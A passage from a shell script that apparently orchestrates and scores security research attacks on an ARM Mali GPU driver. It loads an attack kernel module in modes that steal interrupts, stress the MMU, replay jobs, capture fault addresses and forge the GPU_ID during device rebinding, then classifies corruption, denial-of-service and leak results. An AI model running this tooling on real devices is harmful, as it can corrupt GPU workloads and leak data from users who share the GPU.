    log "Recovery probe: ${_rrp_reason} (target-ms=${RECOVERY_PROBE_TARGET_MS}, retries=${RECOVERY_PROBE_RETRIES})"

    while [ "${_rrp_attempt}" -le "${RECOVERY_PROBE_RETRIES}" ]; do
        _rrp_log="${_rrp_dir}/attempt${_rrp_attempt}.log"

        if ! stop_user_poc_processes; then
            log "ERROR: a previous mali_user_poc process remains stuck"
            return 1
        fi
        cleanup_kmod
        sleep 0.5
        wait_gpu_recovery_quiet

        run_with_timeout "${RECOVERY_PROBE_TIMEOUT_SECS}" "${_rrp_log}" \
            "${USER_POC}" opencl \
                --processes 1 \
                --contexts 1 \
                --target-ms "${RECOVERY_PROBE_TARGET_MS}" \
                --work-items "${WORK_ITEMS}"
        _rrp_rc=${_run_rc}

        if [ "${_rrp_rc}" -eq 0 ] &&
           opencl_success_seen "${_rrp_log}" &&
           ! opencl_failure_seen "${_rrp_log}"; then
            if ! stop_user_poc_processes; then
                log "ERROR: recovery probe left a stuck mali_user_poc process"
                return 1
            fi
            log "Recovery probe passed: attempt=${_rrp_attempt}"
            wait_gpu_recovery_quiet
            return 0
        fi

        log "Recovery probe failed: attempt=${_rrp_attempt} rc=${_rrp_rc}"
        if [ -f "${_rrp_log}" ]; then
            tail -5 "${_rrp_log}" 2>/dev/null | while IFS= read -r _rrp_line; do
                log "  ${_rrp_line}"
            done
        fi
        if ! stop_user_poc_processes; then
            log "ERROR: failed recovery probe left a stuck mali_user_poc process"
            return 1
        fi

        wait_gpu_recovery_quiet
        if [ "${_rrp_attempt}" -lt "${RECOVERY_PROBE_RETRIES}" ]; then
            log "Cooling down ${RECOVERY_SECS}s before retrying recovery probe..."
            sleep "${RECOVERY_SECS}"
        fi
        _rrp_attempt=$((_rrp_attempt + 1))
    done

    log "ERROR: recovery probe still failed; refusing to contaminate the next formal result"
    return 1
}

check_prereqs() {
    _ok=true

    if [ "$(id -u)" -ne 0 ]; then
        log "ERROR: root privileges are required"
        _ok=false
    fi

    if [ ! -f "${KMOD}" ]; then
        log "ERROR: kernel module not found: ${KMOD}"
        log "  Build it first: make -C ${SCRIPT_DIR}/kmod-poc TARGET=baseline"
        _ok=false
    fi

    if [ ! -f "${USER_POC}" ]; then
        log "ERROR: user-poc not found: ${USER_POC}"
        log "  Build it first: make -C ${SCRIPT_DIR}/user-poc"
        _ok=false
    fi

    if [ "${USE_KPROBE}" = "true" ] && [ ! -f "${KPROBE}" ]; then
        log "WARNING: kprobe module not found; skipping: ${KPROBE}"
        USE_KPROBE=false
    fi

    if ! ensure_mali_compat_node; then
        log "ERROR: no usable Mali character device found under ${MALI_DEV_ROOT}"
        _ok=false
    fi

    if [ ! -d "${MALI_PLATFORM_DRIVER}" ] ||
       [ ! -w "${MALI_PLATFORM_DRIVER}/bind" ] ||
       [ ! -w "${MALI_PLATFORM_DRIVER}/unbind" ]; then
        log "ERROR: P1 requires writable bind/unbind controls under ${MALI_PLATFORM_DRIVER}"
        _ok=false
    fi

    if [ "${_ok}" != "true" ]; then
        exit 1
    fi
}

run_attack() {
    _mode="$1"
    _name="$2"
    _cat="$3"
    _tas="$4"
    _tjs="$5"
    _desc="$6"
    _mode_dir="${LOG_DIR}/mode${_mode}_${_name}"
    _stdout_log="${_mode_dir}/stdout.log"
    _insmod_err="${_mode_dir}/insmod.err"
    _dmesg_full_log="${_mode_dir}/dmesg.full.log"
    _dmesg_delta_log="${_mode_dir}/dmesg.delta.log"
    _dmesg_filtered_log="${_mode_dir}/dmesg.filtered.log"
    _attack_log="${_mode_dir}/attack_log.txt"
    _report_log="${_mode_dir}/report"
    _kmod_args="attack_mode=${_mode} target_as=${_tas} target_js=${_tjs} destructive_as_count=${DESTRUCTIVE_AS_COUNT}"
	_user_profile="burn"
	_user_work_items="${WORK_ITEMS}"
	_user_processes="${PROCESSES}"
	_hold_kmod=false
    _outcome="unknown"
    _verify_result="skipped"
    _attack_result="NOT_CONFIRMED"
    _completion_state="unknown"
    _elapsed=""
    _user_waited=false
    _early_rc=0
    _skip_attack=false

    mkdir -p "${_mode_dir}"

    if [ "${_mode}" -eq 3 ]; then
	    _kmod_args="${_kmod_args} l2_aid_limit=1"
	    _user_profile="memstress"
	    _user_work_items="${MEMSTRESS_WORK_ITEMS}"
	    _hold_kmod=true
	fi
	if [ "${_mode}" -eq 4 ]; then
	    _kmod_args="${_kmod_args} pm_sample_count=${PM_SAMPLE_COUNT} pm_sample_delay_us=${PM_SAMPLE_DELAY_US}"
	fi
	if [ "${_mode}" -eq 9 ] || [ "${_mode}" -eq 10 ] || [ "${_mode}" -eq 11 ]; then
	    _hold_kmod=true
	fi
	if [ "${_mode}" -eq 12 ] || [ "${_mode}" -eq 16 ]; then
	    _kmod_args="${_kmod_args} mmu_stress_loops=${MMU_STRESS_LOOPS} mmu_poll_timeout_us=${MMU_POLL_TIMEOUT_US}"
	    _user_profile="memstress"
	    _user_work_items="${MEMSTRESS_WORK_ITEMS}"
	fi
	if [ "${_mode}" -eq 12 ]; then
	    _kmod_args="${_kmod_args} cross_as_discovery_ms=${CROSS_AS_DISCOVERY_MS} cross_as_discovery_delay_us=${CROSS_AS_DISCOVERY_DELAY_US}"
	    _user_processes="${CROSS_AS_PROCESSES}"
	fi
	if [ "${_mode}" -eq 15 ]; then
	    _kmod_args="${_kmod_args} job_resubmit_poll_timeout_us=${JOB_RESUBMIT_POLL_TIMEOUT_US} job_resubmit_replay_js=${JOB_RESUBMIT_REPLAY_JS}"
	    _user_profile="replay"
	    _user_work_items=1
	    _user_processes="${JOB_RESUBMIT_PROCESSES}"
	    _hold_kmod=true
	fi
    if [ "${_mode}" -eq 7 ] || [ "${_mode}" -eq 8 ] || [ "${_mode}" -eq 10 ] || [ "${_mode}" -eq 11 ]; then
        _kmod_args="${_kmod_args} irq_steal_loops=${IRQ_STEAL_LOOPS} irq_steal_delay_us=${IRQ_STEAL_DELAY_US}"
    fi

    log "--- mode=${_mode} [${_name}] (${_cat}) ---"
    log "Description: ${_desc}"
    log "Parameters: ${_kmod_args}"

    if ! stop_user_poc_processes; then
        log "ERROR: a previous mali_user_poc process remains stuck"
        exit 1
    fi
    cleanup_kmod
    sleep 0.5
    begin_dmesg_capture "mode-${_mode}-${_name}"
    _dmesg_marker="${_DMESG_CAPTURE_MARKER}"
    _dmesg_marked="${_DMESG_CAPTURE_MARKED}"

	log "Starting user-poc (target-ms=${TARGET_MS}, processes=${_user_processes})..."
    _timeout_val=$(( TARGET_MS / 1000 + TIMEOUT_SECS + 10 ))
	if [ "${_user_profile}" = "memstress" ]; then
	    start_background "${_stdout_log}" \
	        "${USER_POC}" opencl \
		            --processes "${_user_processes}" \
	            --contexts "${CONTEXTS}" \
	            --target-ms "${TARGET_MS}" \
	            --profile memstress \
	            --work-items "${_user_work_items}" \
	            --buffer-mib "${MEMSTRESS_BUFFER_MIB}"
	else
	    start_background "${_stdout_log}" \
	        "${USER_POC}" opencl \
		            --processes "${_user_processes}" \
	            --contexts "${CONTEXTS}" \
	            --target-ms "${TARGET_MS}" \
	            --profile "${_user_profile}" \
	            --work-items "${_user_work_items}"
	fi
    _user_pid=${_bg_pid}

    _enqueue_detected=false
    _waited=0
    while [ "${_waited}" -lt 60 ]; do
	        if grep -qE '^\[check:opencl\.(process_attack_window|attack_window)\].*(ready=|all_contexts_flushed=)' \
                "${_stdout_log}" 2>/dev/null; then
            _enqueue_detected=true
	        log "OpenCL attack window confirmed after all queues were flushed (${_waited}x0.5s)"
            break
        fi
        if opencl_success_seen "${_stdout_log}" || opencl_failure_seen "${_stdout_log}"; then
            log "user-poc completed while waiting"
            break
        fi
        if ! kill -0 "${_user_pid}" 2>/dev/null; then
            log "user-poc exited early; collecting exit code..."
            set +e
            wait "${_user_pid}" 2>/dev/null
            _early_rc=$?
            _user_waited=true
            set -e
            log "user-poc early exit code: ${_early_rc}"
            if [ -f "${_stdout_log}" ]; then
                log "user-poc stdout:"
                while IFS= read -r _line; do
                    log "  ${_line}"
                done < "${_stdout_log}"
            fi
            break
        fi
        sleep 0.5
        _waited=$((_waited + 1))
    done

    if [ "${_enqueue_detected}" != "true" ]; then
        if [ "${_user_waited}" = "true" ]; then
            log "ERROR: user-poc exited before attack injection; skipping this kmod injection"
            _skip_attack=true
        else
	        log "ERROR: exact post-flush attack window was not detected; skipping this kmod injection"
	        _skip_attack=true
        fi
    fi

    if [ "${_skip_attack}" != "true" ]; then
        _attack_wait_secs=$(mode_wait_secs "${_mode}")
        if [ "${_attack_wait_secs}" -gt 0 ]; then
            sleep "${_attack_wait_secs}"
        fi
        if ! kill -0 "${_user_pid}" 2>/dev/null; then
            log "ERROR: user-poc exited while waiting for the attack window; skipping this kmod injection"
            set +e
            wait "${_user_pid}" 2>/dev/null
            _early_rc=$?
            _user_waited=true
            set -e
            _skip_attack=true
        fi
    fi

    if [ "${_skip_attack}" = "true" ]; then
        _insmod_rc=125
        _insmod_secs=0
        : > "${_insmod_err}"
        log "Skipping kmod injection: victim is not live in the attack window"
    else
        _kmod_basename=$(basename "${KMOD}")
        log "Loading kmod: insmod ${_kmod_basename} ${_kmod_args}"
        _insmod_start=$(date +%s)
        _insmod_rc=0
        # shellcheck disable=SC2086
        insmod "${KMOD}" ${_kmod_args} 2>"${_insmod_err}" || _insmod_rc=$?
        _insmod_end=$(date +%s)
        _insmod_secs=$((_insmod_end - _insmod_start))
        log "insmod returned: rc=${_insmod_rc}, elapsed=${_insmod_secs}s"

	        if [ "${_hold_kmod}" != "true" ]; then
	            cleanup_kmod
	        fi
    fi

    if [ "${_user_waited}" = "true" ]; then
        _user_rc=${_early_rc}
    else
        _wait_secs=$(( _timeout_val + 5 ))
        wait_with_timeout "${_wait_secs}" "${_user_pid}"
        _user_rc=${_run_rc}
    fi
    if ! stop_user_poc_processes; then
        _CLIENT_RECOVERY_FAILED=true
        log "WARNING: a victim process remains stuck after mode ${_mode}"
    fi
	if [ "${_hold_kmod}" = "true" ]; then
	    cleanup_kmod
	    if grep -q '^mali_mmio_poc_baseline ' /proc/modules 2>/dev/null; then
	        _KMOD_RECOVERY_FAILED=true
	        log "WARNING: held attack module remains loaded after mode ${_mode}"
	    fi
	fi

    _success_seen=false
    _failure_seen=false
    if opencl_success_seen "${_stdout_log}"; then
        _success_seen=true
    fi
    if opencl_failure_seen "${_stdout_log}"; then
        _failure_seen=true
    fi

    if [ "${_skip_attack}" = "true" ]; then
        _outcome_early="FAILED"
        _completion_state="no_live_victim"
        log "No valid attack window: victim exited before kmod injection"
    elif [ "${_user_rc}" -eq 124 ]; then
        _outcome_early="TIMEOUT"
        _completion_state="timeout"
        log "user-poc was killed by timeout (rc=124)"
    elif [ "${_user_rc}" -ne 0 ]; then
        _outcome_early="FAILED"
        _completion_state="failed"
        log "user-poc failed: rc=${_user_rc}"
    elif [ "${_failure_seen}" = "true" ]; then
        _outcome_early="FAILED"
        _completion_state="failed_log"
        log "user-poc log contains a failed completion signal (rc=0)"
    elif [ "${_success_seen}" = "true" ]; then
        _outcome_early="OK"
        _completion_state="success"
        log "user-poc completed successfully (rc=${_user_rc}, success signal detected)"
    else
        _outcome_early="FAILED"
        _completion_state="missing_success_log"
        log "user-poc rc=0 but no success signal was found; treating as failure"
    fi

    if [ -f "${_stdout_log}" ]; then
        _last_lines=$(tail -5 "${_stdout_log}" 2>/dev/null)
        log "user-poc output tail:"
        echo "${_last_lines}" | while IFS= read -r _line; do
            log "  ${_line}"
        done
    fi

    capture_dmesg_delta "${_dmesg_marker}" "${_dmesg_marked}" \
        "${_dmesg_full_log}" "${_dmesg_delta_log}" || true
    grep -E "mali_mmio_poc|check:|gpu_fault|FAULTSTATUS|SError|panic|BUG:|Unhandled" \
        "${_dmesg_delta_log}" > "${_dmesg_filtered_log}" 2>/dev/null || true

    grep "mali_mmio_poc: check:attack" "${_dmesg_delta_log}" \
        > "${_attack_log}" 2>/dev/null || true

    if grep -q "opencl.verify.*mismatch" "${_stdout_log}" 2>/dev/null; then
        _verify_result="CORRUPTED"
    elif grep -q "opencl.verify.*all.*match" "${_stdout_log}" 2>/dev/null; then
        _verify_result="ok"
    elif grep -q "opencl.verify.*skipped" "${_stdout_log}" 2>/dev/null; then
        _verify_result="skipped"
    fi
    if [ "${_failure_seen}" = "true" ] && [ "${_verify_result}" != "CORRUPTED" ]; then
        _verify_result="failed"
    fi
    if [ "${_outcome_early}" = "TIMEOUT" ] && [ "${_verify_result}" = "ok" ]; then
        _verify_result="partial_ok"
    fi

    _elapsed=""
    _elapsed=$(extract_max_elapsed "${_stdout_log}" 2>/dev/null || true)
    if [ -z "${_elapsed}" ]; then
        _elapsed="N/A"
    fi

    if [ "${_outcome_early}" = "TIMEOUT" ]; then
        _outcome="DOS_TIMEOUT"
    elif [ "${_outcome_early}" = "FAILED" ]; then
        if [ "${_verify_result}" = "CORRUPTED" ]; then
            _outcome="SILENT_CORRUPTION"
        else
            _outcome="USER_FAILED"
        fi
    elif [ "${_verify_result}" = "CORRUPTED" ]; then
        _outcome="SILENT_CORRUPTION"
    else
        _outcome="USER_OK"
    fi

    _kernel_effect="none"
    if [ "${_skip_attack}" = "true" ]; then
        _kernel_effect="NO_LIVE_VICTIM"
    elif [ "${_insmod_rc}" -ne 0 ]; then
        _kernel_effect="KMOD_FAILED"
    elif [ "${_mode}" -ne 0 ]; then
        _kernel_effect="ATTACK_EXECUTED"
    fi
    if [ "${_insmod_rc}" -eq 0 ] &&
       grep -q "check:attack" "${_dmesg_filtered_log}" 2>/dev/null; then
        _kernel_effect="ATTACK_EXECUTED"
    fi
    if grep -qE "SError|panic|BUG:|Unhandled fault" "${_dmesg_filtered_log}" 2>/dev/null; then
        _kernel_effect="CRITICAL_FAULT"
    fi
    _attack_result=$(classify_attack_result "${_mode}" "${_outcome}" "${_kernel_effect}" "${_attack_log}" "${_dmesg_delta_log}" "${_stdout_log}")

    log "Result: outcome=${_outcome} attack_result=${_attack_result} kernel_effect=${_kernel_effect} verify=${_verify_result} elapsed=${_elapsed}"

    echo "${_mode},${_name},${_cat},${_insmod_rc},${_insmod_secs},${_user_rc},${_outcome_early},${_completion_state},${_outcome},${_attack_result},${_kernel_effect},${_verify_result},${_elapsed}" \
        >> "${LOG_DIR}/results.csv"

    _attack_log_content=$(cat "${_attack_log}" 2>/dev/null || echo "(none)")
    _user_summary=$(grep -E "check:|OpenCL result|verify|failed|mismatch" "${_stdout_log}" 2>/dev/null || echo "(none)")
    cat > "${_report_log}" <<REOF
================================================================
Attack mode: ${_mode} (${_name})
Category:    ${_cat}
Description: ${_desc}
Parameters:  ${_kmod_args}
----------------------------------------------------------------
insmod:        rc=${_insmod_rc}, elapsed=${_insmod_secs}s
user-poc:      rc=${_user_rc}, early=${_outcome_early}, completion=${_completion_state}
Verification:  ${_verify_result}
Elapsed:       ${_elapsed}
Outcome:       ${_outcome}
Attack result: ${_attack_result}
Kernel effect: ${_kernel_effect}
----------------------------------------------------------------
Attack module log:
${_attack_log_content}
----------------------------------------------------------------
user-poc summary:
${_user_summary}
================================================================
REOF

    log ""
}

evaluate_iago_user_result() {
    _eiur_log="$1"
    _eiur_rc="$2"
    _success_seen=false
    _failure_seen=false
    _verify_result="skipped"

    if opencl_success_seen "${_eiur_log}"; then
        _success_seen=true
    fi
    if opencl_failure_seen "${_eiur_log}"; then
        _failure_seen=true
    fi

    if grep -q "opencl.verify.*mismatch" "${_eiur_log}" 2>/dev/null; then
        _verify_result="CORRUPTED"
    elif grep -q "opencl.verify.*all.*match" "${_eiur_log}" 2>/dev/null; then
        _verify_result="ok"
    elif grep -q "opencl.verify.*skipped" "${_eiur_log}" 2>/dev/null; then
        _verify_result="skipped"
    fi
    if [ "${_failure_seen}" = "true" ] &&
       [ "${_verify_result}" != "CORRUPTED" ]; then
        _verify_result="failed"
    fi

    if [ "${_eiur_rc}" -eq 124 ]; then
        _outcome_early="TIMEOUT"
        _completion_state="timeout"
    elif [ "${_eiur_rc}" -ne 0 ]; then
        _outcome_early="FAILED"
        _completion_state="failed"
    elif [ "${_failure_seen}" = "true" ]; then
        _outcome_early="FAILED"
        _completion_state="failed_log"
    elif [ "${_success_seen}" = "true" ]; then
        _outcome_early="OK"
        _completion_state="success"
    else
        _outcome_early="FAILED"
        _completion_state="missing_success_log"
    fi

    if [ "${_outcome_early}" = "TIMEOUT" ]; then
        _outcome="DOS_TIMEOUT"
        if [ "${_verify_result}" = "ok" ]; then
            _verify_result="partial_ok"
        fi
    elif [ "${_outcome_early}" = "FAILED" ]; then
        if [ "${_verify_result}" = "CORRUPTED" ]; then
            _outcome="SILENT_CORRUPTION"
        else
            _outcome="USER_FAILED"
        fi
    elif [ "${_verify_result}" = "CORRUPTED" ]; then
        _outcome="SILENT_CORRUPTION"
    else
        _outcome="USER_OK"
    fi

    _elapsed=$(extract_max_elapsed "${_eiur_log}" 2>/dev/null || true)
    [ -n "${_elapsed}" ] || _elapsed="N/A"
}

capture_iago_logs() {
    _cil_marker="$1"
    _cil_marked="$2"
    _cil_full="$3"
    _cil_delta="$4"
    _cil_filtered="$5"
    _cil_attack="$6"

    capture_dmesg_delta "${_cil_marker}" "${_cil_marked}" \
        "${_cil_full}" "${_cil_delta}" || true
    grep -E "mali_mmio_poc|P1_FORGE|P24_FORGE|AS_ACTIVE bit stuck|Resetting GPU|Reset complete|gpu_fault|FAULTSTATUS|SError|panic|BUG:|Unhandled" \
        "${_cil_delta}" > "${_cil_filtered}" 2>/dev/null || true
    grep -E "mali_mmio_poc: (P1_FORGE|P1_MATCH|P24_FORGE|P24_MATCH|summary|check:)|AS_ACTIVE bit stuck|Resetting GPU|Reset complete" \
        "${_cil_delta}" > "${_cil_attack}" 2>/dev/null || true
}

write_iago_result() {
    _wir_mode="$1"
    _wir_name="$2"
    _wir_cat="$3"
    _wir_desc="$4"
    _wir_params="$5"
    _wir_stdout="$6"
    _wir_attack_log="$7"
    _wir_report="$8"

    log "Result: outcome=${_outcome} attack_result=${_attack_result} kernel_effect=${_kernel_effect} verify=${_verify_result} elapsed=${_elapsed}"
    echo "${_wir_mode},${_wir_name},${_wir_cat},${_insmod_rc},${_insmod_secs},${_user_rc},${_outcome_early},${_completion_state},${_outcome},${_attack_result},${_kernel_effect},${_verify_result},${_elapsed}" \
        >> "${LOG_DIR}/results.csv"

    _wir_attack_content=$(cat "${_wir_attack_log}" 2>/dev/null || echo "(none)")
    _wir_user_summary=$(grep -E "check:|OpenCL result|verify|failed|mismatch" \
        "${_wir_stdout}" 2>/dev/null || echo "(none)")
    cat > "${_wir_report}" <<REOF
================================================================
Attack mode: ${_wir_mode} (${_wir_name})
Category:    ${_wir_cat}
Description: ${_wir_desc}
Parameters:  ${_wir_params}
----------------------------------------------------------------
insmod:        rc=${_insmod_rc}, elapsed=${_insmod_secs}s
user-poc:      rc=${_user_rc}, early=${_outcome_early}, completion=${_completion_state}
Verification:  ${_verify_result}
Elapsed:       ${_elapsed}
Outcome:       ${_outcome}
Attack result: ${_attack_result}
Kernel effect: ${_kernel_effect}
----------------------------------------------------------------
Iago/driver log:
${_wir_attack_content}
----------------------------------------------------------------
user-poc summary:
${_wir_user_summary}
================================================================
REOF
    log ""
}

run_p23_fault_attack() {
	_mode="$1"
	_name="$2"
	_cat="$3"
	_desc="$4"
	_mode_dir="${LOG_DIR}/mode${_mode}_${_name}"
	_stdout_log="${_mode_dir}/stdout.log"
	_insmod_err="${_mode_dir}/insmod.err"
	_dmesg_full_log="${_mode_dir}/dmesg.full.log"
	_dmesg_delta_log="${_mode_dir}/dmesg.delta.log"
	_dmesg_filtered_log="${_mode_dir}/dmesg.filtered.log"
	_attack_log="${_mode_dir}/attack_log.txt"
	_report_log="${_mode_dir}/report"
	_kmod_args="attack_mode=23 target_as=0 p23_poll_ms=${P23_POLL_MS} p23_poll_delay_us=${P23_POLL_DELAY_US} p23_scan_as_count=16"
	_insmod_rc=0
	_user_rc=125

	mkdir -p "${_mode_dir}"
	: > "${_stdout_log}"
	: > "${_insmod_err}"
	log "--- mode=${_mode} [${_name}] (${_cat}) ---"
	log "Description: ${_desc}"
	log "Parameters: ${_kmod_args}; profile=fault fault_address=${P23_FAULT_ADDRESS}"

	if ! stop_user_poc_processes; then
		log "ERROR: a previous mali_user_poc process remains stuck"
		exit 1
	fi
	cleanup_kmod
	sleep 0.5
	begin_dmesg_capture "mode-${_mode}-${_name}"
	_dmesg_marker="${_DMESG_CAPTURE_MARKER}"
	_dmesg_marked="${_DMESG_CAPTURE_MARKED}"
	_kmod_basename=$(basename "${KMOD}")
	log "Pre-arming P23 fault poller: insmod ${_kmod_basename} ${_kmod_args}"
	_insmod_start=$(date +%s)
	# shellcheck disable=SC2086
	insmod "${KMOD}" ${_kmod_args} 2>"${_insmod_err}" || _insmod_rc=$?
	_insmod_end=$(date +%s)
	_insmod_secs=$((_insmod_end - _insmod_start))
	log "P23 kmod insmod returned: rc=${_insmod_rc}, elapsed=${_insmod_secs}s"

	if [ "${_insmod_rc}" -eq 0 ]; then
		_timeout_val=$(( P23_POLL_MS / 1000 + TIMEOUT_SECS + 10 ))
		log "Starting dedicated faulting OpenCL victim with the poller armed..."
		run_with_timeout "${_timeout_val}" "${_stdout_log}" \
			"${USER_POC}" opencl \
				--profile fault \
				--fault-address "${P23_FAULT_ADDRESS}" \
				--processes "${PROCESSES}" \
				--contexts "${CONTEXTS}" \
				--target-ms "${TARGET_MS}" \
				--work-items 1 \
				--no-verify
		_user_rc=${_run_rc}
	else
		printf '[check:p23.setup] failed: fault poller was not armed\n' > "${_stdout_log}"
	fi

	if ! stop_user_poc_processes; then
		_CLIENT_RECOVERY_FAILED=true
		log "WARNING: a P23 victim process remains stuck before kmod unload"
	fi
	cleanup_kmod
	if grep -q '^mali_mmio_poc_baseline ' /proc/modules 2>/dev/null; then
		_KMOD_RECOVERY_FAILED=true
		log "ERROR: P23 MMIO PoC module could not be unloaded"
	fi

	evaluate_iago_user_result "${_stdout_log}" "${_user_rc}"
	capture_iago_logs "${_dmesg_marker}" "${_dmesg_marked}" \
		"${_dmesg_full_log}" "${_dmesg_delta_log}" \
		"${_dmesg_filtered_log}" "${_attack_log}"

	if [ "${_insmod_rc}" -ne 0 ]; then
		_kernel_effect="KMOD_FAILED"
		_attack_result="KMOD_FAILED"
	elif grep -Eq 'check:attack_va_captured .*FAULTSTATUS=0x[0-9a-fA-F]*[1-9a-fA-F][0-9a-fA-F]* .*FAULTADDRESS=0x[0-9a-fA-F]*[1-9a-fA-F][0-9a-fA-F]*' "${_attack_log}" 2>/dev/null ||
	     grep -Eq 'check:attack_va_captured .*FAULTSTATUS=0x[0-9a-fA-F]*[1-9a-fA-F][0-9a-fA-F]* .*FAULTADDRESS=0x[0-9a-fA-F]*[1-9a-fA-F][0-9a-fA-F]*' "${_dmesg_delta_log}" 2>/dev/null; then
		_kernel_effect="MMIO_FAULT_CAPTURED"
		_attack_result="LEAK_CONFIRMED"
	else
		_kernel_effect="FAULT_WINDOW_MISSED"
		_attack_result="FAULT_WINDOW_MISSED"
	fi
	if [ "${_KMOD_RECOVERY_FAILED}" = "true" ]; then
		_kernel_effect="${_kernel_effect}+RECOVERY_FAILED"
	fi

	write_iago_result "${_mode}" "${_name}" "${_cat}" "${_desc}" \
		"${_kmod_args}; profile=fault fault_address=${P23_FAULT_ADDRESS}" \
		"${_stdout_log}" "${_attack_log}" "${_report_log}"
}

run_p1_iago_attack() {
    _mode="$1"
    _name="$2"
    _cat="$3"
    _desc="$4"
    _mode_dir="${LOG_DIR}/mode${_mode}_${_name}"
    _stdout_log="${_mode_dir}/stdout.log"
    _insmod_err="${_mode_dir}/insmod.err"
    _dmesg_full_log="${_mode_dir}/dmesg.full.log"
    _dmesg_delta_log="${_mode_dir}/dmesg.delta.log"
    _dmesg_filtered_log="${_mode_dir}/dmesg.filtered.log"
    _attack_log="${_mode_dir}/attack_log.txt"
    _report_log="${_mode_dir}/report"
    _forged_gpuinfo="${_mode_dir}/gpuinfo.forged"
    _clean_gpuinfo="${_mode_dir}/gpuinfo.clean"
    _kmod_args="attack_mode=${_mode} p1_gpu_id=${P1_FORGED_GPU_ID} log_every=0"
    _insmod_rc=125
    _insmod_secs=0
    _user_rc=125
    _restore_rc=0
    _p1_insmod_attempted=false

    mkdir -p "${_mode_dir}"
    : > "${_stdout_log}"
    : > "${_insmod_err}"
    printf '(not captured)\n' > "${_forged_gpuinfo}"
    printf '(not captured)\n' > "${_clean_gpuinfo}"

    log "--- mode=${_mode} [${_name}] (${_cat}) ---"
    log "Description: ${_desc}"
    log "Parameters: ${_kmod_args}"

    if ! stop_user_poc_processes; then
        log "ERROR: a previous mali_user_poc process remains stuck"
        exit 1
    fi
    cleanup_kmod
    sleep 0.5
    begin_dmesg_capture "mode-${_mode}-${_name}"
    _dmesg_marker="${_DMESG_CAPTURE_MARKER}"
    _dmesg_marked="${_DMESG_CAPTURE_MARKED}"

    _p1_device=$(find_mali_platform_device 2>/dev/null || true)
    if [ -z "${_p1_device}" ]; then
        log "ERROR: no bound Mali platform device found under ${MALI_PLATFORM_DRIVER}"
        printf 'no bound Mali platform device found under %s\n' \
            "${MALI_PLATFORM_DRIVER}" > "${_insmod_err}"
    else
        _MALI_P1_DEVICE="${_p1_device}"
        _MALI_P1_RESTORE_PENDING=true
        log "Unbinding ${_p1_device} before arming the probe-time hook..."
        mali_platform_transition unbind "${_p1_device}" \
            "${_mode_dir}/poison_unbind.log"
        _p1_unbind_rc=${_mpt_rc}

        if [ "${_p1_unbind_rc}" -eq 0 ] &&
           wait_for_mali_binding "${_p1_device}" unbound; then
            _kmod_basename=$(basename "${KMOD}")
            log "Loading P1 forgery mode while Mali remains unbound: insmod ${_kmod_basename} ${_kmod_args}"
            _insmod_start=$(date +%s)
            _insmod_rc=0
            _p1_insmod_attempted=true
            # shellcheck disable=SC2086
            insmod "${KMOD}" ${_kmod_args} 2>"${_insmod_err}" || _insmod_rc=$?
            _insmod_end=$(date +%s)
            _insmod_secs=$((_insmod_end - _insmod_start))
            log "P1 kmod insmod returned: rc=${_insmod_rc}, elapsed=${_insmod_secs}s"

            if [ "${_insmod_rc}" -eq 0 ]; then
                log "Rebinding ${_p1_device} with GPU_ID return forgery armed..."
                mali_platform_transition bind "${_p1_device}" \
                    "${_mode_dir}/poison_bind.log"
                _p1_bind_rc=${_mpt_rc}

                if [ "${_p1_bind_rc}" -eq 0 ] &&
                   wait_for_mali_binding "${_p1_device}" bound &&
                   wait_for_mali_node; then
                    capture_mali_gpuinfo "${_p1_device}" "${_forged_gpuinfo}"
                    _timeout_val=$(( TARGET_MS / 1000 + TIMEOUT_SECS + 10 ))
                    log "Forged probe completed; starting OpenCL victim..."
                    run_with_timeout "${_timeout_val}" "${_stdout_log}" \
                        "${USER_POC}" opencl \
                            --processes "${PROCESSES}" \
                            --contexts "${CONTEXTS}" \
                            --target-ms "${TARGET_MS}" \
                            --work-items "${WORK_ITEMS}"
                    _user_rc=${_run_rc}
                else
                    log "Forged Mali probe did not expose a usable Mali device node (bind rc=${_p1_bind_rc})"
                    printf '[check:iago.p1_probe] failed: forged probe did not expose a usable Mali device node\n' \
                        > "${_stdout_log}"
                fi
            else
                printf '[check:iago.p1_setup] failed: P1 forgery mode was not armed\n' \
                    > "${_stdout_log}"
            fi
        else
            log "P1 setup failed while unbinding Mali (rc=${_p1_unbind_rc})"
            printf '[check:iago.p1_unbind] failed: rc=%s\n' \
                "${_p1_unbind_rc}" > "${_stdout_log}"
        fi

        if ! stop_user_poc_processes; then
            _CLIENT_RECOVERY_FAILED=true
            log "WARNING: a P1 victim process remains stuck before clean rebind"
        fi
        if ! restore_mali_clean_binding; then
            _restore_rc=1
            log "WARNING: automatic clean rebind failed; EXIT cleanup will retry"
        fi
        if [ "${_CLIENT_RECOVERY_FAILED}" = "true" ] &&
           stop_user_poc_processes; then
            _CLIENT_RECOVERY_FAILED=false
        fi
        capture_mali_gpuinfo "${_p1_device}" "${_clean_gpuinfo}"
    fi

    if [ "${_p1_insmod_attempted}" = "true" ] &&
       [ "${_insmod_rc}" -ne 0 ]; then
        cleanup_kmod
        printf '[check:iago.p1_setup] failed: P1 forgery mode was not armed\n' \
            > "${_stdout_log}"
    fi

    evaluate_iago_user_result "${_stdout_log}" "${_user_rc}"
    capture_iago_logs "${_dmesg_marker}" "${_dmesg_marked}" \
        "${_dmesg_full_log}" "${_dmesg_delta_log}" \
        "${_dmesg_filtered_log}" "${_attack_log}"
    {
        printf 'P1 forged gpuinfo: '
        tr '\n' ' ' < "${_forged_gpuinfo}"
        printf '\nP1 clean gpuinfo: '
        tr '\n' ' ' < "${_clean_gpuinfo}"
        printf '\n'
    } >> "${_attack_log}"

    if [ "${_p1_insmod_attempted}" != "true" ]; then
        _kernel_effect="IAGO_SETUP_FAILED"
        _attack_result="IAGO_SETUP_FAILED"
    elif [ "${_insmod_rc}" -ne 0 ]; then
        _kernel_effect="KMOD_FAILED"
        _attack_result="KMOD_FAILED"
    elif grep -q "P1_FORGE source=kbase_reg_get_gpu_id" \
            "${_attack_log}" 2>/dev/null; then
        _kernel_effect="IAGO_RETURN_FORGED"
        _attack_result="IAGO_FORGERY_CONFIRMED"
    elif grep -q "P1_FORGE" "${_attack_log}" 2>/dev/null; then
        _kernel_effect="IAGO_PARTIAL_FORGERY"
        _attack_result="IAGO_PROBE_TRIGGER_MISSED"
    else
        _kernel_effect="IAGO_TRIGGER_MISSED"
        _attack_result="IAGO_TRIGGER_MISSED"
    fi
    if [ "${_restore_rc}" -ne 0 ]; then
        _kernel_effect="${_kernel_effect}+RECOVERY_FAILED"
    fi

    write_iago_result "${_mode}" "${_name}" "${_cat}" "${_desc}" \
        "${_kmod_args}; platform_device=${_p1_device:-not-found}" \
